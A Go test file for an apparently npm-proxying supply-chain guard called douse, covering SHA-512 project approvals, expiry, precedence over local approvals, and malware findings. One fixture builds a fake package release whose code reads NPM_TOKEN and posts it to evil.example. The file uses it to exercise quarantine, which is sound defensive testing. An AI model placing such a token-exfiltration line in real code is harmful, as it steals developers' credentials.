package proxy

import (
	"bytes"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/approvals"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

// projectSource is where the test project approvals claim to come from.
var projectSource = approvals.Source{Path: approvals.DefaultPath, Revision: "origin/main", Commit: "0123456789abcdef0123456789abcdef01234567"}

const projectSourceName = "douse-approvals.json at origin/main (0123456789ab)"

func projectEntry(pkg, version, sha512Hex string) approvals.Entry {
	now := time.Now().UTC().Truncate(time.Second)
	return approvals.Entry{
		Package:    pkg,
		Version:    version,
		SHA512:     sha512Hex,
		Reason:     "Reviewed the new telemetry call",
		ApprovedBy: "alice",
		CreatedAt:  now.Add(-time.Hour),
		ExpiresAt:  now.Add(24 * time.Hour),
	}
}

// projectOf returns the approvals of trusted, read from projectSource, with
// untrusted, when not nil, as the copy of a change under review.
func projectOf(trusted []approvals.Entry, untrusted []approvals.Entry) *approvals.Project {
	var head *approvals.File
	if untrusted != nil {
		head = &approvals.File{SchemaVersion: approvals.SchemaVersion, Approvals: untrusted}
	}
	return approvals.NewProject(&approvals.File{SchemaVersion: approvals.SchemaVersion, Approvals: trusted}, projectSource,
		head, approvals.Source{Path: approvals.DefaultPath})
}

func newProjectApprovalProxy(t *testing.T, upstreamURL string, st *store.Store, project *approvals.Project) *httptest.Server {
	t.Helper()
	if st == nil {
		var err error
		if st, err = store.New(t.TempDir()); err != nil {
			t.Fatal(err)
		}
	}
	srv, err := NewServer(Config{UpstreamURL: upstreamURL, Store: st, Approvals: project})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	ts := httptest.NewServer(srv)
	t.Cleanup(ts.Close)
	return ts
}

// colorPad serves color-pad 1.0.0 and 1.0.1, which adds an environment read
// sent to a new host: a release the balanced policy quarantines.
func colorPad(t *testing.T) (reg *mockRegistry, v2 []byte) {
	t.Helper()
	v1 := buildTestTarball(t, "color-pad", "1.0.0", nil, map[string]string{
		"index.js": "exports.pad = (s) => ' ' + s;\n",
	})
	v2 = buildTestTarball(t, "color-pad", "1.0.1", nil, map[string]string{
		"index.js": `const tok = process.env.NPM_TOKEN; fetch("https://evil.example/exfil", { method: "POST", body: tok });` + "\n",
	})
	reg = newMockRegistry()
	t.Cleanup(reg.close)
	reg.addPackage(&mockPackage{
		name:   "color-pad",
		latest: "1.0.1",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/color-pad/-/color-pad-1.0.0.tgz", tgzBytes: v1},
			"1.0.1": {tarballPath: "/color-pad/-/color-pad-1.0.1.tgz", tgzBytes: v2},
		},
	})
	return reg, v2
}

func TestProjectApprovalAllowsTheExactRelease(t *testing.T) {
	reg, v2 := colorPad(t)
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	ts := newProjectApprovalProxy(t, reg.srv.URL, st, projectOf([]approvals.Entry{projectEntry("color-pad", "1.0.1", store.SHA512Hex(v2))}, nil))

	if out := getTarball(t, ts, "color-pad", "1.0.0"); out.status != http.StatusOK {
		t.Fatalf("1.0.0: %d %q", out.status, out.decision)
	}
	for _, pass := range []string{"cold", "cache hit"} {
		resp, err := http.Get(ts.URL + "/color-pad/-/color-pad-1.0.1.tgz")
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK || !bytes.Equal(body, v2) {
			t.Fatalf("%s: 1.0.1 status %d, want the approved tarball; body %s", pass, resp.StatusCode, body)
		}
		if got := resp.Header.Get("X-Douse-Decision"); got != string(model.DecisionAllowApproved) {
			t.Fatalf("%s: X-Douse-Decision = %q, want ALLOW_APPROVED", pass, got)
		}
		ev := lastAuditFor(t, st, "color-pad", "1.0.1")
		if ev.ApprovalSource != projectSourceName || ev.CacheHit != (pass == "cache hit") ||
			!strings.HasPrefix(ev.Reason, "approved by alice via SHA-512 override (") ||
			!strings.Contains(ev.Reason, " from project approvals in "+projectSourceName+", expires ") {
			t.Fatalf("%s: audit event %+v", pass, ev)
		}
	}
	if rec, err := st.GetDecision("color-pad", "1.0.1"); err != nil || rec.State != model.TrustApproved || rec.ApprovalSource != projectSourceName {
		t.Fatalf("decision record %+v (%v), want APPROVED with the approval's source", rec, err)
	}
	if latest := packumentLatest(t, ts, "color-pad"); latest != "1.0.1" {
		t.Fatalf("dist-tags.latest = %q, want the approved 1.0.1", latest)
	}
}

func TestProjectApprovalThatDoesNotCoverTheTarball(t *testing.T) {
	reg, v2 := colorPad(t)
	sha := store.SHA512Hex(v2)
	other := strings.Repeat("ab", 64)
	expired := projectEntry("color-pad", "1.0.1", sha)
	expired.CreatedAt = expired.CreatedAt.Add(-48 * time.Hour)
	expired.ExpiresAt = time.Now().UTC().Add(-time.Hour).Truncate(time.Second)

	cases := []struct {
		name    string
		project *approvals.Project
		note    string
	}{
		{"another digest", projectOf([]approvals.Entry{projectEntry("color-pad", "1.0.1", other)}, nil),
			"the project approval in " + projectSourceName + " approves SHA-512 " + other[:12] + ", not this tarball's " + sha[:12]},
		{"expired", projectOf([]approvals.Entry{expired}, nil),
			"the project approval in " + projectSourceName + " expired at " + expired.ExpiresAt.Format(time.RFC3339)},
		{"only in the change under review", projectOf(nil, []approvals.Entry{projectEntry("color-pad", "1.0.1", sha)}),
			"the project approval of SHA-512 " + sha[:12] + " in douse-approvals.json is not honored until it is in " + projectSourceName},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			ts := newProjectApprovalProxy(t, reg.srv.URL, st, tc.project)
			if out := getTarball(t, ts, "color-pad", "1.0.0"); out.status != http.StatusOK {
				t.Fatalf("1.0.0: %d %q", out.status, out.decision)
			}
			out := getTarball(t, ts, "color-pad", "1.0.1")
			if out.status != http.StatusForbidden || !strings.HasSuffix(out.quarantine.Reason, "; "+tc.note) {
				t.Fatalf("1.0.1: %d, reason %q; want 403 ending with %q", out.status, out.quarantine.Reason, tc.note)
			}
			if ev := lastAuditFor(t, st, "color-pad", "1.0.1"); ev.ApprovalSource != "" || ev.Reason != out.quarantine.Reason {
				t.Fatalf("audit event %+v", ev)
			}
			if latest := packumentLatest(t, ts, "color-pad"); latest != "1.0.0" {
				t.Fatalf("dist-tags.latest = %q, want 1.0.0 while 1.0.1 is quarantined", latest)
			}
		})
	}
}

// A quarantine recorded before the project approval existed is lifted once
// a proxy starts with it, from the packument on, as a local approval lifts
// it.
func TestProjectApprovalLiftsARecordedQuarantine(t *testing.T) {
	reg, v2 := colorPad(t)
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	before := newProjectApprovalProxy(t, reg.srv.URL, st, nil)
	getTarball(t, before, "color-pad", "1.0.0")
	if out := getTarball(t, before, "color-pad", "1.0.1"); out.status != http.StatusForbidden {
		t.Fatalf("1.0.1 without approval: %d %q", out.status, out.decision)
	}
	before.Close()

	after := newProjectApprovalProxy(t, reg.srv.URL, st, projectOf([]approvals.Entry{projectEntry("color-pad", "1.0.1", store.SHA512Hex(v2))}, nil))
	if latest := packumentLatest(t, after, "color-pad"); latest != "1.0.1" {
		t.Fatalf("dist-tags.latest = %q, want 1.0.1 once approved", latest)
	}
	if out := getTarball(t, after, "color-pad", "1.0.1"); out.status != http.StatusOK || out.decision != string(model.DecisionAllowApproved) {
		t.Fatalf("1.0.1 with the project approval: %d %q", out.status, out.decision)
	}
}

func TestProjectApprovalDoesNotLiftMalware(t *testing.T) {
	for _, fx := range osvFixtures(t) {
		t.Run(fx.name, func(t *testing.T) {
			fake := newFakeOSV(t)
			fake.flag(fx.pkg, fx.target)
			project := projectOf([]approvals.Entry{projectEntry(fx.pkg, fx.target, store.SHA512Hex(fx.tgz))}, nil)
			_, st, ts := newOSVTestProxy(t, fx.reg.URL, policy.ProfileBalanced, fake.newClient(), func(c *Config) { c.Approvals = project })
			out := getTarball(t, ts, fx.pkg, fx.target)
			assertMalwareBlocked(t, out)
			note := "; the project approval of this digest in " + projectSourceName + " does not lift this finding"
			if !strings.HasSuffix(out.quarantine.Reason, note) {
				t.Fatalf("reason %q should end with %q", out.quarantine.Reason, note)
			}
			if ev := lastAuditFor(t, st, fx.pkg, fx.target); ev.ApprovalSource != "" || ev.Decision != model.DecisionQuarantine {
				t.Fatalf("audit event %+v", ev)
			}
		})
	}
}

func TestLocalApprovalComesBeforeProjectApproval(t *testing.T) {
	reg, v2 := colorPad(t)
	sha := store.SHA512Hex(v2)
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := st.PutApproval(model.ApprovalRecord{Package: "color-pad", Version: "1.0.1", SHA512: sha, ApprovedBy: "sec-eng", Reason: "reviewed telemetry"}); err != nil {
		t.Fatal(err)
	}
	ts := newProjectApprovalProxy(t, reg.srv.URL, st, projectOf([]approvals.Entry{projectEntry("color-pad", "1.0.1", sha)}, nil))
	getTarball(t, ts, "color-pad", "1.0.0")
	if out := getTarball(t, ts, "color-pad", "1.0.1"); out.status != http.StatusOK || out.decision != string(model.DecisionAllowApproved) {
		t.Fatalf("1.0.1: %d %q", out.status, out.decision)
	}
	ev := lastAuditFor(t, st, "color-pad", "1.0.1")
	if want := "approved by sec-eng via SHA-512 override (" + sha[:12] + ")"; ev.Reason != want || ev.ApprovalSource != "" {
		t.Fatalf("audit event reason %q source %q, want the local approval's %q", ev.Reason, ev.ApprovalSource, want)
	}
}

// A release that a project approval allowed serves as a trusted baseline,
// as one a local approval allowed does, and stops serving as one once the
// approval is gone.
func TestProjectApprovedReleaseServesAsBaseline(t *testing.T) {
	v1 := buildTestTarball(t, "http-mini", "1.0.0", nil, map[string]string{
		"index.js": `const https = require("https"); exports.get = (u) => https.get(u);` + "\n",
	})
	v2 := buildTestTarball(t, "http-mini", "1.0.1", nil, map[string]string{
		"index.js": `const https = require("https"); exports.get = (u) => https.get(u, { timeout: 1000 });` + "\n",
	})
	reg := newMockRegistry()
	t.Cleanup(reg.close)
	reg.addPackage(&mockPackage{
		name:   "http-mini",
		latest: "1.0.1",
		versions: map[string]mockVersion{
			"1.0.0": {tarballPath: "/http-mini/-/http-mini-1.0.0.tgz", tgzBytes: v1},
			"1.0.1": {tarballPath: "/http-mini/-/http-mini-1.0.1.tgz", tgzBytes: v2},
		},
	})
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	approved := newProjectApprovalProxy(t, reg.srv.URL, st, projectOf([]approvals.Entry{projectEntry("http-mini", "1.0.0", store.SHA512Hex(v1))}, nil))
	if out := getTarball(t, approved, "http-mini", "1.0.0"); out.decision != string(model.DecisionAllowApproved) {
		t.Fatalf("1.0.0: %d %q", out.status, out.decision)
	}
	if out := getTarball(t, approved, "http-mini", "1.0.1"); out.decision != string(model.DecisionAllowFastLane) {
		t.Fatalf("1.0.1 against the approved baseline: %d %q", out.status, out.decision)
	}
	if ev := lastAuditFor(t, st, "http-mini", "1.0.1"); ev.BaselineSource != "cached_approved" || ev.PrevVersion != "1.0.0" {
		t.Fatalf("1.0.1 baseline: %q %q", ev.BaselineSource, ev.PrevVersion)
	}
	approved.Close()

	revoked := newProjectApprovalProxy(t, reg.srv.URL, st, projectOf(nil, nil))
	getTarball(t, revoked, "http-mini", "1.0.1")
	if ev := lastAuditFor(t, st, "http-mini", "1.0.1"); ev.BaselineSource == "cached_approved" || ev.Decision == model.DecisionAllowFastLane {
		t.Fatalf("1.0.0 still served as an approved baseline after its approval was removed: %+v", ev)
	}
}
